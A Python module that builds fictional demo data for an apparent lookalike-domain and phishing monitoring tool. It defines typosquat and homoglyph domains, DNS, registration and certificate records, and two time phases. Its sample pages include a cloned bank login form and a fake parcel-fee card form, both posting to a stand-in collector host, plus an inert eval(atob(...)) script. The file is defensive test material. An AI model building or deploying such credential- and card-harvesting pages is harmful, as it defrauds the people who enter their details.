"""A made-up internet for trying the tool offline. Every site here is fictional.

It has two moments, so that history and comparison can be shown too: phase 1 is the default,
and phase 2 is some weeks later, when a few sites have changed.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

from .net import CertRecord, CtEntry, DnsAnswer, Registration, SourceStatus
from .page import Page, icon_digest, parse
from .safe_http import Tls

TARGET = "northbank.example"
TARGETS = {TARGET: "Northbank", "parcelway.example": "Parcelway"}

_OFFICIAL = """<html><head><title>Northbank | Sign in</title>
<link rel="icon" href="/icon.png"><link rel="stylesheet" href="/main.css"></head><body>
<header><img src="/logo.png"><nav><a>Personal</a><a>Business</a><a>Help</a></nav></header>
<main><h1>Welcome to Northbank online banking</h1><p>Sign in to see your accounts,
move money and pay your bills safely.</p><form action="/session"><label>Customer
number</label><input name="id"><label>Password</label><input type="password">
<button>Sign in</button></form></main><footer><p>Northbank is a fictional bank.</p></footer>
</body></html>"""

_CLONE = (_OFFICIAL.replace('action="/session"', 'action="https://collector.invalid/x"')
          .replace('src="/logo.png"', 'src="https://www.northbank.example/logo.png"'))
_FAN = """<html><head><title>North Bank Climbing Club</title></head><body><h1>Climb with us</h1>
<p>We meet on the north bank of the river every Tuesday evening. New climbers are welcome.</p>
</body></html>"""
_PARKED = """<html><head><title>This domain is for sale</title></head><body>
<p>This domain is for sale. Contact the owner to make an offer.</p></body></html>"""

_PARCEL = """<html><head><title>Parcelway - Track your delivery</title>
<link rel="icon" href="/p.png"></head><body><header><img src="/p-logo.png"><nav><a>Track</a>
<a>Send</a><a>Returns</a></nav></header><main><h1>Track your Parcelway delivery</h1>
<p>Enter the tracking number from your confirmation message to see where your parcel is today.</p>
<form action="/track"><label>Tracking number</label><input name="tracking"><button>Track</button></form>
</main><footer><p>Parcelway is a fictional courier.</p></footer></body></html>"""
_FEE = """<html><head><title>Parcelway redelivery fee</title><meta name="robots" content="noindex"></head>
<body><header><img src="https://parcelway.example/p-logo.png"></header><main><h1>Your parcel is waiting</h1>
<p>Pay the redelivery fee of 1.99 today to release your Parcelway parcel.</p><form method="post"
action="https://collector.invalid/pay"><label>Card number</label><input name="cardnumber"><label>CVV</label>
<input name="cvv"><button>Pay now</button></form></main><script>eval(atob("ZGVtbw=="))</script></body></html>"""

# domain: (html or None, final URL or None, registered days ago, mail, icon)
_SITES = {
    "northbank-login.example": (_CLONE, None, 3, True, b"nb"),
    "n0rthbank.example": (_CLONE, None, 45, False, b""),
    "northbank-online.example": (_PARKED, None, 900, False, b""),
    "northbanks-climbing.example": (_FAN, None, 2400, True, b"club"),
    "nothbank.example": (_OFFICIAL, "https://northbank.example/", 3000, False, b"nb"),
    "nortbank.example": (None, None, 12, True, b""),
}
_PARCEL_SITES = {
    "parcelway-pay.example": (_FEE, None, 6, False, b""),
    "xn--parcelwy-76g.example": (_PARCEL, None, 20, True, b"pw"),  # Cyrillic a
    "parcelways.example": (_PARKED, None, 1500, False, b""),
}
# What is different some weeks later.
_LATER = {
    "northbank-online.example": (_CLONE, None, 900, True, b"nb"),   # Parked name put to use.
    "nortbank.example": (_PARKED, None, 12, False, b""),            # A page has appeared.
    "n0rthbank.example": None,                                      # Taken down.
    "northbank-verify.example": (_CLONE, None, 1, True, b"nb"),     # Newly registered.
    "parcelway-pay.example": None,
}
_CERTS = {"northbank.example": 40, "northbank-login.example": 2, "northbanks-climbing.example": 60,
          "parcelway.example": 30, "parcelway-pay.example": 5}


def _ago(days: int) -> str:
    return (datetime.now(timezone.utc) - timedelta(days=days)).isoformat(timespec="seconds")


class DemoNetwork:
    demo = True

    def __init__(self, phase: int = 1):
        self.phase = phase
        self.sites = {**_SITES, **_PARCEL_SITES}
        self.certs = dict(_CERTS)
        if phase > 1:
            self.sites = {k: v for k, v in {**self.sites, **_LATER}.items() if v}
            self.certs["northbank-verify.example"] = 1
        self.sources = {"demo": SourceStatus("demo", "Built-in fictional data (no network used)", 1,
                                             last_used=_ago(0))}

    def probe(self, host: str) -> DnsAnswer:
        if host not in self.sites:
            return DnsAnswer("nxdomain")
        return DnsAnswer("resolves", ["192.0.2.10" if self.phase == 1 or host != "northbank-login.example"
                                      else "198.51.100.23"])

    def has_mail(self, host):
        return self.sites[host][3]

    def dns_records(self, host):
        return {"NS": ["ns1.fictional-dns.example"], "AAAA": [], "TXT": [],
                "MX": [f"10 mail.{host}"] if self.sites[host][3] else []}

    def registration(self, domain) -> Registration:
        return Registration(True, _ago(self.sites[domain][2]), registrar="Fictional Registrar Ltd",
                            nameservers=["ns1.fictional-dns.example"], source="demo")

    def ct_records(self, brand) -> dict[str, CtEntry]:
        return {d: CtEntry({d, f"www.{d}"}, [CertRecord(
            "O=Fictional Certificate Authority", f"CN={d}", _ago(age), _ago(age - 90), f"{i:08x}", [d])])
            for i, (d, age) in enumerate(self.certs.items(), 1) if brand in d}

    def fetch(self, domain) -> Page:
        official = {TARGET: (_OFFICIAL, b"nb"), "parcelway.example": (_PARCEL, b"pw")}
        if domain in official:
            (html, icon), final = official[domain], None
        else:
            html, final, _, _, icon = self.sites[domain]
        if html is None:
            raise OSError("connection refused")
        page = parse(final or f"https://{domain}/", html)
        page.icon_hash = icon_digest(icon)
        page.status, page.content_type, page.server = 200, "text/html", "demo"
        if final:
            page.redirects = [{"url": f"https://{domain}/", "status": 301}]
        page.tls = Tls(True, issuer="O=Fictional Certificate Authority", subject=f"CN={domain}",
                       not_before=_ago(self.certs.get(domain, 50)), not_after=_ago(-40), names=[domain])
        return page
